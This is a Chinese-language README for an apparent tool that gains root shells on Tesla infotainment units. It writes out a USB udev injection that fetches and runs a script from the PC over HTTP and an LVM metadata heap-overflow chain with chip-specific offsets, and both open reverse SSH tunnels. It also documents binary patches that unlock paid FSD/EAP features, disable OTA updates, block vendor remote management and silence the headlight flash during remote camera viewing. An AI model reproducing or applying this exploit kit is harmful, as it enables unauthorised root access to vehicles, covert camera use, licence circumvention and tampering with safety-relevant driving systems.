<div align="center">

# Tesla Root SSH

**特斯拉车机一键 Root + SSH 通道 —— Windows / macOS 双平台**

利用车机 udev 的 `REMOVE_CMD` 触发链：特制 U 盘 → 拔盘触发 → 车机从本机 `HTTP:8000` 下载并执行脚本 → 建立反向 SSH 隧道 → 本机拿到 root shell。
**2026.26.300.12 车机**走另一条 LVM 触发链（`B_66030` 恶意 PV 元数据 → LBA0 加载器 → LBA 131072 root 代理），同样建立反向 SSH 隧道；两条链并行，界面里各自一个按钮。

Windows 版（C# / .NET 10 WinForms）与 macOS 版（SwiftUI）功能与中文文案 1:1 对应，**卡密 / 联网激活已完全移除**。

</div>

---

## 目录

- [它做什么](#它做什么)
- [原理](#原理)
- [双平台对照](#双平台对照)
- [仓库结构](#仓库结构)
- [快速开始](#快速开始)
- [五个页面](#五个页面)
- [从源码构建](#从源码构建)
- [实现细节与已知坑](#实现细节与已知坑)
- [常见问题](#常见问题)
- [免责声明](#免责声明)

---

## 它做什么

车机固件里有一段 udev 规则，会读取 U 盘末尾扇区的内容，把其中的 `E:xxx=yyy` 解析成环境变量，并在拔盘时以 root 执行 `REMOVE_CMD`。本项目就是这条链路的完整实现：

1. 往 U 盘**末尾第 N-2 扇区**写 512 字节（不动其他数据，U 盘里的文件照常保留）
2. U 盘插到车机 USB 口，等 3~5 秒拔出
3. 车机以 root 执行 `curl http://<PC_IP>:8000/fixip.sh | sh`
4. `fixip.sh` 装好一个独立 sshd（:2222）和一个 `revwatch.sh` 守护进程
5. `revwatch.sh` 用 `ssh -R` 把车机 `127.0.0.1:2222` 反向映射到电脑的 `127.0.0.1:2200`
6. 电脑 `ssh -i id_tesla -p 2200 root@127.0.0.1` → 车机 root shell

隧道建立后，图形界面提供**配置开关表**（读车机 `ldvs` 配置、改值、回读校验）、**自定义命令**、**文件管理**（浏览 / 编辑 / 上传 / 下载，保存前自动 `.bak`）、**AI 帮改**（用你自己的 OpenAI 兼容中转，让 AI 从内置候选里挑要改的项）、**车机补丁**（哨兵回放 / 库补丁组 / SR 显示增强）。

---

## 原理

```
        PC (Windows / macOS)                        Tesla 车机 (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl 拉 fixip.sh / a.sh
                                                 fixip.sh: 装 sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (车机用自己的 sshd 监听 2222)

  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **车机 → PC:2222**：用户固定为 `rev`，用 `id_rev` 私钥认证；服务端只放行转发到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}` 端口
- **PC → `root@127.0.0.1:2200`**：用 `id_tesla` 私钥，得到车机 root shell
- **U 盘载荷格式**：`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<命令>\n`，补零到 512 字节；写入 LBA = `总扇区数 - 2`
- **触发命令**：`/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:8000/fixip.sh && break; done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'`

`/home` 分区重启后保留，所以**落地过一次之后，后续重连不再需要写盘** —— 直接点「只启动 SSH 通道」即可。

### 300.12（AMD）车机：LVM 触发链

2026.26.300.12 上 `REMOVE_CMD` 这条路走不通了，改走 **LVM PV 元数据**（`B_66030`）触发：

```
        PC (Windows / macOS)                        Tesla 车机 300.12 (LVM)
 ─────────────────────────────                 ──────────────────────────────
  U 盘（整盘 128 MiB 镜像） ──── USB ─────────▶  udev → lvm pvscan 读 LBA0 的恶意 PV 元数据
                                                  → 执行 LBA0 的 /bin/sh 加载器
                                                  → dd skip=131072 count=16 | setsid /bin/sh
                                                  → LBA 131072 的 root 代理：
                                                     装 sshd:2222 + revwatch（id_rev 反连 PC:2222）
                                                     + 从 HTTP:8000 拉 fixip.sh
  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **镜像布局**（128 MiB / 262144 × 512B）：LBA 0..20 = `B_66030_blob.bin`（LBA0 加载器 + LVM2 元数据），LBA 131072..131084 = `ssh_agent.sh`（≤ 8192 字节，`REV_HOSTS`/`REV_PORT` 由生成器替换），其余全零
- **`REV_HOSTS` 写死在镜像里**：生成镜像时把当前选中的网卡 IP 填进去，换 Wi-Fi / 换 IP 要重做整盘
- **整盘写入会清空 U 盘**（≥ 128 MiB 的专用盘），和 `REMOVE_CMD` 的「只写末 512 字节」不同 —— 界面里是另一个按钮，写前会弹确认
- 车机侧装的东西和 200.x 完全一致：`sshd :2222`（`id_tesla` 公钥）+ `revwatch`（`id_rev` 反连）+ `curl` 拉 `/home/tesla/fixip.sh`，所以隧道建立后的配置/命令/文件/AI/补丁各页照常用
- 产物：`mac/lvm/B_66030_blob.bin`（sha256 `2c04da17…`）+ `mac/lvm/ssh_agent.sh`（模板，含 cgroup 迁移块 + fixip 拉取块）

#### 两套芯片：AMD（Ryzen）与 Atom（Intel MCU2）

300.12 的 `lvm2` 是同一个 2.03.31，但 AMD 与 Atom（Intel MCU2）的 rootfs 是**两份不同编译产物**，`cmd_context` 的堆偏移不重合。恶意 PV 元数据里 `testlv` 的 `stripes` 数组有 4 个特殊 extent 值就是「受控数据」（越界写进 `cmd_context` 一带）：

| 槽位 | AMD（`B_66030`） | Atom（社区实测） |
|---|---|---|
| pe49（= `cmd->filter` − 0x230） | 417287 = 0x65e07 | **433687 = 0x69e17** |
| pe55 | 268362996 | 268362996 |
| pe59 | 268132868 | 268132868 |
| pe61 | 266562673 | **266586921 = 0xfe3cb29** |

界面 2b 区多了「车机芯片」下拉（AMD / Atom），`lvm_usb.py --build --chip atom` 会在 AMD 原厂 blob 上**原地改这 4 个数字并重算 LVM2 的两处 CRC**（`mda_header` 自身 + `raw_locn[0]`），不另存 blob 文件；AMD 原厂 blob 一字节不动。选错芯片的表现是：`pvscan` 读完元数据就退出（不执行 LBA0 加载器），车机没有任何反应也不报错。`--inspect` 会按 blob 的 sha256 回显识别出的芯片（`chip: amd|atom`）。

---

## 双平台对照

| 方面 | Windows 版 | macOS 版 |
|---|---|---|
| 界面 | C# / .NET 10 WinForms | SwiftUI（单文件 `main.swift`） |
| 后端 | 内嵌 Windows Python 3.13（`scripts/runtime/`）+ asyncssh | 系统 `/usr/bin/python3` + `_vendor/asyncssh` |
| 造盘 | `\\.\PhysicalDriveN` + WMI 枚举 | `/dev/rdiskN` + `diskutil` |
| 提权 | `app.manifest` asInvoker，写盘时提示右键「以管理员身份运行」（UAC） | `sudo` 运行写盘命令 |
| 防火墙 | `netsh advfirewall` | 首次监听系统弹窗「允许来电连接」 |
| 业务脚本 | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / 密钥 —— **与原版逐字节一致** | 同上，同一份文件 |
| 卡密验证 | 原版 `trs-activate.pages.dev` + 绑机 —— **已移除** | 同，已移除 |
| 启动页调试 | 环境变量 `TRS_PAGE=1..5` | 环境变量 `ROOTSSH_PAGE=home/config/cmd/files/ai` |
| 崩溃日志 | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` 是唯一有平台差异的业务脚本：Windows 分支把备份写到 `%APPDATA%\TeslaRootSSH\backups` 并强制 stdout 为 UTF-8（见[已知坑](#实现细节与已知坑)）。

---

## 仓库结构

```
tesla-rootssh/
├── win/                      Windows 版（.NET 10 WinForms）
│   ├── *.cs                  界面 + 业务（Page*.cs 对应五个页签）
│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           车机配置项候选表（320 项）
│   └── scripts/              Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py 反向 SSH :2222
│       ├── car_config.py     配置读写 / dump / export
│       ├── fixip.template.sh 车机脚本模板
│       ├── a.sh              车机常驻 agent（可选）
│       └── ssh/              密钥对
├── mac/                      macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              一键编译 + 打包 + ad-hoc 签名
│   ├── run.sh                启动 / 停止 8000 + 2222
│   ├── make_usb.py           造盘（写盘 / 生成镜像 / 检查 / 恢复）
│   ├── usbdisk.py            纯 Python 造 MBR + FAT32 镜像
│   ├── lvm_usb.py            300.12 LVM 触发盘（--build / --inspect / --device）
│   ├── lvm/
│   │   ├── B_66030_blob.bin  恶意 PV 元数据 + LBA0 加载器（10752 B）
│   │   └── ssh_agent.sh      LBA 131072 root 代理模板（__ REV_HOSTS / REV_PORT）
│   ├── netinfo.py            探测本机私有 IP / MAC
│   ├── make_fixip.py         用本机 IP 填 fixip.template.sh
│   ├── connect.sh            连车机 root shell
│   └── ssh/
├── docs/
│   └── 安卓移植可行性.md       Android 端移植可行性调研（含 libaums / MINA SSHD 源码核对）
├── esp32/                    ESP32-S3 无线 U 盘 gadget（诊断 + 免插盘，见 esp32/README.md）
│   └── lvm_gadget/
│       ├── lvm_gadget.ino    Arduino sketch（USB MSC + Wi-Fi AP + HTTP 遥测）
│       ├── usb_blob_amd.h    AMD blob 头（lvm_usb.py --emit-esp32-headers 生成）
│       └── usb_blob_atom.h   Atom blob 头（同上）
└── assets/
```

---

## 快速开始

### Windows

1. 下载 Release 里的 `TeslaRootSSH-win-x64.zip`，解压到任意目录（**不要只拷 exe，要整个目录**，`scripts/` 必须一起在）
2. 右键 `TeslaRootSSH.exe` →「以管理员身份运行」（写 U 盘需要）
3. ①页选好网卡（显示 PC 的 IP / MAC）→ 选好 U 盘 → 点「一键制作 U 盘并启动 SSH」（200.x 及以下固件）
   **300.12 固件**：选好 U 盘 → 点 2b 区的「制作 300.12 LVM 触发盘（整盘写）」（会清空该 U 盘）
4. 把 U 盘插到车机 USB 口，等 3~5 秒（300.12 等 5~10 秒）拔出
5. 状态栏出现「车机隧道 2200：已连通」后，点「进入 Root SSH」

### macOS

```sh
# 1) 启动服务（会先生成 fixip.sh，再起 8000 / 2222）
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) 制作并写入 U 盘（会清空该盘！先 diskutil list 确认）
#    多网卡时建议用 --ips 只指定「车机同网段的那台 PC 的 IP」
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) U 盘插车机 USB 口，等 3~5 秒拔出，隧道自动建立

# 4) 连接 root shell
./connect.sh

# 停止
./run.sh stop
```

也可以直接下载 Release 里的 `Tesla-Root-SSH.dmg`，拖进「应用程序」后打开（已 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」）。

只生成镜像不写盘，先看效果：

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # 只看 512 字节载荷扇区

# 300.12：只生成 128 MiB LVM 镜像（写到 ~/Library/Application Support/TeslaRootSSH/lvm_B_66030_usb.img）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y"
# Atom（Intel MCU2）车机：加 --chip atom（只换元数据 pe 调参，其余一样）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y" --chip atom
# 整盘写入 U 盘（会清空；需 root；--yes 确认）
sudo .venv/bin/python lvm_usb.py --device /dev/rdiskN --ips "192.168.x.y" --yes
# 只读检查该盘是不是 300.12 LVM 触发盘（blob / 代理 / REV_HOSTS / chip）
.venv/bin/python lvm_usb.py --inspect /dev/diskN
```

---

## 五个页面

| 页签 | 作用 |
|---|---|
| **① U 盘 / SSH 通道** | 选网卡（读 IP / MAC）、选 U 盘（显示目标 LBA）、一键制作、只启动 SSH、进入 Root SSH、扇区检查、恢复 U 盘原扇区、实时状态与日志；**2b 区**：300.12 LVM 触发盘（整盘 128 MiB、会清空 U 盘）+ LVM 盘检查 |
| **② 车机配置开关** | 隧道连通时用 `car_config.py --dump` 读车机真实当前值，否则回落到 `catalog.tsv`；勾选改值后写入并**回读校验**，支持「还原初始」「导出 CSV」 |
| **③ 自定义命令** | 单行 Linux 命令通过 SSH 在车机执行，输出/报错实时显示，支持历史（↑↓）、停止、清屏 |
| **④ 文件管理** | `ls -la` 浏览、编辑保存（自动生成 `.bak`）、还原 `.bak`、上传 / 下载（scp 走 :2200） |
| **⑤ AI 帮改** | 填你自己的 OpenAI 兼容中转地址 / Key / 模型；AI **只从内置候选里选**可改项，写入仍走车机 `sdv` 并回读校验 |
| **⑥ 车机补丁** | 都是「改车机自带二进制 / 库 → bind-mount 覆盖 → 重启服务」，不改 `/usr` 原件，车机重启后失效需重跑。**A 哨兵回放**：按**符号名**定位 `QtCarServer` 的 `hasMobileDashcamViewer / mobileDashcamViewerEnabled / hasWebcamFeature`（不再写死偏移）+ `libQtCarGUI` 三处（CN 跳转改 jmp、入口恒 true、`WebcamSwitch::updateSwitch` 去 premium 门控），建远程录像标志文件，并做**实时哨兵**（`hermes-livestream` 去 factory 门控 + `GUI_mobileCameraAccessEnabled=true`）；另有独立按钮**能力全放开**（参考 ZZctines/tesla-infoz-webcam-unlock）：对 `QtCarServer / libQtCarGUI / libQtCarVAPI` 三库按符号名把 10 个 `VehicleUtils` 摄像头能力函数（Capabilities / Feature / MobileDashcam / Summon / Selfie / SentryPreviews / CabinCamera / Photobooth）入口打成 `b001c39090` 恒 true + GUI 的 `WebCamSettings::isAvailable`，另建 `remote_photobooth_enabled`；**不闪灯**（独立按钮）：按符号名定位 `WebcamCommandHandler::headlightTimerTick()`，入口 3 字节换 `31 c0 c3`（`xor eax,eax; ret`，原厂 `41 57 41` 整段替换才栈平衡）—— 这个 tick 在摄像头会话激活期间把 `GUI_headLightFlashRequest` 写成 1，短路后开实时摄像头大灯不再闪；视频 / 音频 / WebRTC 与接近灯、回家照明、远光、转向灯全不动，跟 A 区共用 `/tmp/QtCarServer.patched` 副本，A 区重跑时会自动补回这 3 字节；**B 库补丁组**：`vent`（副驾出风 / 欢迎动画）、`theater`（剧场 / 全挡视频 / 挡内全屏 / Boombox）、`drivemodes`（加速模式 / 牵引力 / TLSSC / 自动换挡 / AP 限速 / USS 十区）、`otahide`（关闭 OTA / 屏蔽更新弹窗）、`summon`（智能召唤 1000m / 配置变化不重启）、`fsd`（FSD 控制权 / 全能力放开 24 处）、`noelon`（17 个服务桩 + odin 远程执行面封堵）；**C SR 显示增强**：`libApVizGodot` 18 处 dd 补丁 + 注入 lane_smooth 代码页 + `ap_visualization.zip` shader / 配色改写；**D EAP 无模块**（sdv 开关法）：`VAPI_autopilot=Enhanced(2)` + 一组 EAP `FEATURE_*` 开关 + 每 5 秒 keepalive + `/home/tesla/fixip.sh` 开机自启，不碰证书 / `.so` / FSD 专属开关；**E 车机重启后一键恢复**：每次启用都记进 `/home/tesla/.trs_state.json`（`/home` 重启保留），重启后照单重放 |

`catalog.tsv` 格式：`键名 \t 类型 \t 模块 \t 中文说明 \t 默认值 \t ...`（320 项，可自行扩充）。

---

## 从源码构建

### Windows

需要 .NET SDK 10（或在 macOS / Linux 上交叉编译需加 `-p:EnableWindowsTargeting=true`）。

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# 产物：bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/`（内嵌 Python 3.13 + asyncssh）不进版本库，需自行准备：把便携版 Python 放进 `scripts/runtime/`，保证 `runtime/python.exe` 存在。没有内嵌 runtime 时会回落到系统 `python`。

⑥ 页 A 区的「定位偏移」用 `qtcarserver.py` 反汇编 `QtCarServer` 重新算补丁偏移，需要 `capstone` + `pyelftools`：

```powershell
scripts\runtime\python.exe -m pip install capstone pyelftools
```

没装也能用——三处偏移会回落到内置表（仅适用固件 `2026.26.200.11`），但换固件后必须装依赖重新定位。

A 区的 GUI 守卫（`libQtCarGUI.so.1.0.0` 的三处）**不写死偏移**：车机上按 ELF 动态符号表（`.dynstr` → `.dynsym` → `st_value` 经 `PT_LOAD` 换算文件偏移）找 `VehicleUtils::hasMobileDashcamViewer` / `mobileDashcamViewerEnabled` / `WebcamSwitch::updateSwitch`，所以换固件也能自己定位；改法同上游 [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) `docs/remote-camera-p12-r211.md` 与 [tesla-cn-live-camera-mod](https://github.com/981773252/tesla-cn-live-camera-mod)：`hasMobileDashcamViewer` 里 `cmp ebp,0x434e` 后面的 `jne 0x27` 改 `eb 0x27`（取消 CN 排除、保留非 CN 分支），`mobileDashcamViewerEnabled` 入口 6 字节改 `b8 01 00 00 00 c3`（恒 true），`WebcamSwitch::updateSwitch` 里 `call …; test al,al; je` 的那条 `je` 抹成 `90 90`（无 premium 时不再禁用实时画面开关）。改完的库与 B 区库补丁组**共用同一份 `/home/tesla/car-menu/libGUI.patch` 副本**，偏移/原字节记在同目录 `gui_guard.json`（三处；旧版只记 has/en 两处的记录会只补定位 WebcamSwitch 并升成三处）；两边谁先回滚都会检查对方是否还在用这份副本，只有都不用了才 `umount` + 删副本。

**车机 `/bin/grep` 是 busybox，没有 `-b`。** 所以在车机上定位符号不能 `grep -aboF` 拿字节偏移。`mcu_mod.py` 的 `_sym_stname()` 顺序是：① 只有确认是 GNU grep 才用 `/usr/bin/grep -a -b -o -F`（`--version` 里含 GNU；车机 PATH 里 `/bin/grep` 会先命中 busybox，且 `/bin/grep` 与 `/usr/bin/grep` 是两个不同实体）；② 车机 busybox `strings -t d -n <len>` 在 `.dynstr` 切片里按名字精确匹配；③ 最后兜底 `od -An -v -tx1` 全段 hex + `awk index`。三条都只依赖车机自带命令。

**QtCarServer 的 `hasWebcamFeature` 也按符号动态定位**（`_gui_locate([("webcam", SYM_BIN_WEBCAM)], path=BINPATH)`）：在 QtCarServer 的 `.dynsym` 里找 `_ZN12VehicleUtils16hasWebcamFeatureEv`，入口 6 字节改 `b801000000c3`（上报 `VehicleConfig.webcam_supported` / `VehicleState.webcam_available` = true）。找不到只记一条警告，不挡主流程。

**实时哨兵（Live Camera）**：`mcu_mod.py --live` 做两件事 —— ① `/etc/sv/hermes-livestream/run` 里 `if /usr/bin/is-factory-gated 2>/dev/null; then sv once hermes-livestream; exit 0; fi` 整段 awk 去掉（原件备份 `/tmp/hl_run.orig`，改后 `/tmp/hl_run.patched` 校验无 `is-factory-gated` 且还有 `RunSandbox`），bind-mount 覆盖 run、`sv up hermes-livestream`；② `sdv GUI_mobileCameraAccessEnabled true`（带 10 次重试并用 `lv` 回读确认 `true`）。`--apply` 会顺带做这两步；`--live-revert` 单独还原（`sv down` → 卸挂载 → 删副本 → `sdv … false`）。手机端还要 LSPosed 模块 + `patched.bundle`，并开启哨兵模式（见参考仓库 `phone/LSPosedTeslaBundleHook`）。

**回滚卸载必须「先停服务、再逐层卸、失败 `umount -l` 兜底」。** 原来 `revert()` 只 `umount` 一次且没停服务：qtcar / qtcar-carserver 还映射着被覆盖的库/二进制 → `umount` 报 EBUSY，残层就留在 `/proc/mounts` 里，用户得反复点回滚才能卸掉一层。现在统一走 `_umount_all(target)`：循环最多 8 轮，每轮先数 `/proc/mounts` 里该目标有几层，`umount` 失败就 `umount -l` + `sleep 1` 重试，最后回报 `left=N`；调用方（`revert()` / `revert_gui()` / `revert_live()` / `car_patch.revert_lib()`）都先 `sv stop` 对应服务。`apply` 前也会先卸掉旧层，避免叠第二层。

B 区库补丁组（`car_patch.py` + `tesla_groups.py`）共六组二进制补丁（vent / theater / drivemodes / otahide / summon / fsd），全部改同一份 `/home/tesla/car-menu/libGUI.patch` 副本（另改 `libQtCarVAPI.patch`、`libQtCarUtils.patch`），所以做成了**共享副本 + 可组合补丁组**：每组只动自己的字节，回滚一组不会连带回滚其他组；组状态从副本目标字节回读判定（on / off / staged / partial），副本没人用时才卸载并删除。`noelon` 组走纯 shell 分支：把 17 个后台服务的 `run` 用 sleep 桩 bind-mount 覆盖，并把 odin 三个网络脚本改名（sed）。
`fsd` 组移植自上游 [ZZctines/tesla-infoz-fsd-control](https://github.com/ZZctines/tesla-infoz-fsd-control)：`VehicleUtils` / `DasUtils` 共 12 个 FSD 判定恒 true（GUI + VAPI 各 12 处、共 24 处，全部 `b0 01 c3 90 90`），偏移逐条与上游 `patches.txt` 的 od 期望核对一致，与其余五组偏移无冲突。
C 区 SR 显示增强（`sr_enhance.py` + `lane_smooth_data.py`）：**在车机上原地构建**，不搬 155 MB 资源包——只回传 ELF 头 8 KB 算段表布局、zip 中央目录 + 4 个目标条目（shader ~2 KB、三份 `m3_*_colors.tres` 各几百 B），本机改完把字节 `dd` 回车机上的 `/home/tesla/car-menu/libApVizGodot.new` / `ap_visualization.new`（28 处库补丁 + 段表/代码页 + zip 条目）。**构建全程 `apviz` 照常跑，只在最后换挂载时停 2 秒**（老版本在开头就 `sv stop apviz` 去 scp 310 MB，macOS OpenSSH 10 的 scp 默认走 SFTP 子系统而车机 sshd 没有 → 挂死在 900 s 超时，且十几分钟里 SR 画面全空、车模消失）。启用前校验副本尺寸（`2,627,856 B`）与 6 处关键字节（与上游 README 一致），失败自动把 `apviz` 拉回。`weights` hook 保留 `498bbf08070000`（reload scene 调用）不 NOP —— 之前把它一起 NOP 掉会让 `start_frame` 崩溃、车模消失。

C 区还有**路口鸟瞰**（上游 `junction_camera.py`）：左右车道数之和 ≥ 门限（`--side` 2 / 3，0 关）且停止线距离 0~25 m 时，自动切 SR 鸟瞰视角（camera pose 0x13），并绕开 3 s 视角锁定。实现是把上游 keystone 汇编的 3 块（0x141b10 的 129 B 决策块 + 0x142992 / 0x14193b 两处跳板）固化成数据写进 `lane_smooth_data.py`（`junc_code` / `junc_writes`），运行时不再需要 keystone；`--side` 只改代码块里那一个立即数字节。启用前先回读原版相机区 0x140540..0x141caf（约 6 KB）比对上游 `CAMERA_HASH`，不符即中止、不动任何字节；关键字节自检 6 → 10 处。

> 两组都**只在固件 `2026.26.200.11` 上验证过**；换固件前先在真机用「读取现状」比对哈希，不要盲点启用。

### macOS

需要 Xcode Command Line Tools（`swiftc` + `xcrun`）。

```sh
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./build.sh          # 编译 SwiftUI → 拷脚本 → 装 _vendor → Info.plist + 图标 → ad-hoc 签名
open app/RootSSH.app
```

`build.sh` 里的 `-target arm64-apple-macosx26.0` 按需改成本机架构与部署版本。

---

## 300.12 LVM 触发链实现细节

**镜像由 `lvm_usb.py --build` 生成，blob 与代理分两段写入。** `lvm/B_66030_blob.bin`（10752 B，sha256 `2c04da1726c033708702cd8fe850fc7c1171e9297fbb23ef117185b49777122c`）是原 kit 的 `B_66030_agent.img.gz` 前 10752 字节（LBA 0 的 `/bin/sh` 加载器 + LVM2 元数据，后面全是 0）；`lvm/ssh_agent.sh` 是 LBA 131072 的 root 代理模板，生成时把 `REV_HOSTS="..."` / `REV_PORT="..."` 替换成当前网卡 IP。代理**受 8192 字节硬上限**（加载器只 `dd skip=131072 count=16`），`render_agent()` 超长时从 `REV_HOSTS` 尾部逐个丢 IP 直到塞得下（模板本身 7022 B，留给 hosts 约 1170 B，约 55 个 IPv4）。

**Atom 芯片的 blob 是运行时算的**（`retune_blob`）：从 AMD 原厂 blob 复制一份，把 VG 元数据文本里 `stripes` 数组下标 49/55/59/61 的十进制 extent 换成 `PE_ATOM`（位数必须与原值相同，原地替换），再重算 `mda_header` 的两处 CRC（`raw_locn[0].crc` 是文本的 crc、`mda_header.crc` 是 header 前 4 字节之外 508 字节的 crc，算法都是 LVM2 的 `crc32(初值 0xf597a6cf 且终值取反)`，等价于 `zlib.crc32(data, 0xf597a6cf ^ 0xffffffff) ^ 0xffffffff`）。Atom blob 的 sha256 是 `5ea143f9b3ea60c5cdd25c66beaa4e2100bbf46bb337037cbd25649452775e2e`。`retune_blob` 拒绝非 AMD 原厂值的基线（防止对已调参的 blob 二次调参）和位数不同的新值。

**代理脚本对原 kit 的两处改动**（都是 200.x 版本已验证过的坑）：
1. **cgroup 迁移块**：LVM pvscan 由 udev 拉起，代理及其所有子进程（sshd / revwatch）会继承 udev 的 200 MiB 内存 cgroup（200.11 上实测 oom_kill 几十次、隧道随机掉线）。代理开头加 `echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs`，子进程随之进入 1000 MiB 的 apps。
2. **拉 `/home/tesla/fixip.sh`**：代理末尾用 `curl`（兜底 `wget`）从 `REV_HOSTS` 拉 `http://<PC>:8000/fixip.sh` 存到 `/home/tesla/fixip.sh`；仅当车机自带 `/var/etc/ssh/ssh_host_ed25519_key`（固件主机密钥）存在时才 `sh fixip.sh`（否则它的 `sshd_tesla.conf` 会覆盖代理自建的 fallback 主机密钥配置）。`eap_mod.py` 的 EAP 开机自启钩子改的就是这个文件（`fixip.sh` 里 `revwatch.sh` 检测到 `/tmp/revwatch.pid` 已活会立即退出，不冲突）。

**revwatch 的 `@HOSTS@` / `@PORT@` 用 `sed -i.bak -e` 替换**：原 kit 是 `sed -i -e`，GNU sed 没问题，但 BSD/macOS 的 `sed -i` 会把 `-e` 当备份后缀、占位符原样留在文件里（`HOSTS="@HOSTS@"` 卡死等）。`-i.bak` + `rm -f *.bak` 双平台通用（车机 busybox sed 也支持 `-i.bak`）。

**整盘写与 `--inspect` 判断**：整盘 128 MiB 分 4 MiB 块顺序写（部分 USB 桥一次写整盘会短写），写完关句柄重新打开回读校验「LBA 0..20 blob + LBA 131072 起代理」两块；`--inspect` 读同样两块判 `is_lvm_boot`（sha256 比对）与 `has_agent`，并解出当前镜像里的 `REV_HOSTS`。车机加载器每次启动会 `printf L | dd of=$D bs=512 seek=131329`，所以**写完盘后 LBA 131329 那 1 字节是「是否已被车机跑过」的标记**（`0x4C`，`--inspect` 的 `ran` 字段与 `LvmDisk.Inspect` 都会报）。

**车机没反应的诊断：`esp32/` 里有一块 ESP32-S3 的无线 gadget**（USB 大容量存储 + Wi-Fi AP + HTTP 遥测）。它用同一份 blob 在 RAM 里造 128 MiB 虚拟盘，能区分「`pvscan` 根本没读（枚举/udev 问题）」和「读了 MDA 但越界写没命中（pe 调参问题）」，见 [esp32/README.md](esp32/README.md)。两份 blob 头（`usb_blob_amd.h` / `usb_blob_atom.h`）由 `lvm_usb.py --emit-esp32-headers` 生成，sketch 顶部 `#define G_CHIP_ATOM 1` 切芯片；遥测里的 `ran` 就是上面那个 LBA 131329 的 `'L'`。

**U 盘容量**：镜像按 128 MiB 构造（262144×512 B），但实测在 3.75 GB 普通 U 盘上照样触发（车机枚举到的设备名可能是 `/dev/sdb`，代理里 `D="${D:-/dev/sda}"; [ -b "$D" ] || D=/dev/sda` 已兼容回退）。小于 128 MiB 的盘直接拒写。

**车机会拦入站 2222**（实测电脑主动连车机 2222 超时），所以 300.12 也必须走**反向隧道**——`REV_HOSTS` 必须填对 PC 的 IP；管理台/本程序连的始终是 `127.0.0.1:2200`。

---

### AMD 2026.26.300.12 的 EAP 适配

EAP 的 `VAPI_autopilot=Enhanced` 在 AMD 300.12 上会触发 `CarConfigChangeProcessRestarter`：QtCar 重启、配置回落 Basic，再写再重启。`eap_mod.py` 会按精确 SHA-256 识别本机 `libQtCarUtils.so.1.0.0`，把导出符号 `CarConfigChangeProcessRestarter::restartProcess()` 入口改成 `ret` 后 bind-mount；随后先停 QtCar/QtCarVehicle、写 EAP 配置、再启动 UI，避免 UI 读取旧配置。回滚会卸载该库补丁并恢复 xpin。

- AMD30012 原库 SHA-256：`0f23fb29509982e93ddf5154e62deef08fbb36fe612ca1d5972e29c869e6d849`
- 补丁后 SHA-256：`677d92e1b98523e7076478f5a71621f867171877a432b98a476e2fa6ad6d1fa1`
- 文件偏移：`0x47caa0`（符号 VMA `0x47daa0`），首字节 `41` 改为 `c3`
- 只对上述哈希生效；其他构建会跳过补丁，不会盲改。

## 实现细节与已知坑

**U 盘写入位置是 `总扇区数 - 2`，不是最后一个扇区。** Windows 版 `UsbDisk.PayloadOffset()` 按 `(设备长度 / 512 - 2) * 512` 算偏移，再对齐到真实扇区边界；macOS 版 `usbdisk.py` 同理。写错位置车机读不到，且**不会报错**。注意界面显示的 LBA 取自 `IOCTL_DISK_GET_LENGTH_INFO`，不是 WMI 的 `Win32_DiskDrive.Size` —— 后者在虚标容量的 U 盘上会和真实值差出几 MB。

**`catalog.tsv` 必须显式按 UTF-8 读。** Windows 上 Python 子进程 stdout 默认是 ANSI(CP936)，中文会变成 `????`。修法：`car_config.py` 开头 `os.name == "nt"` 时对 `sys.stdout/stderr` 调 `reconfigure(encoding="utf-8")`，`Backend.RunPython` 同时设 `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8`，读文件用 `Encoding.UTF8`。

**部署必须整体复制目录。** 只拷 `exe + dll` 会因缺 `System.Security.Principal.Windows.dll` 抛 `FileNotFoundException` 后静默退出。用 `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`。

**反向 SSH 的端口转发必须显式放行。** asyncssh 的 `SSHServer.server_requested()` 决定是否接受 `ssh -R`；不实现则车机 `ssh -R` 静默失败、`revwatch` 无限重试。本项目的放行条件是 `listen_host ∈ {127.0.0.1, localhost, ::1}` 且 `listen_port ∈ {2200, 2201}`。

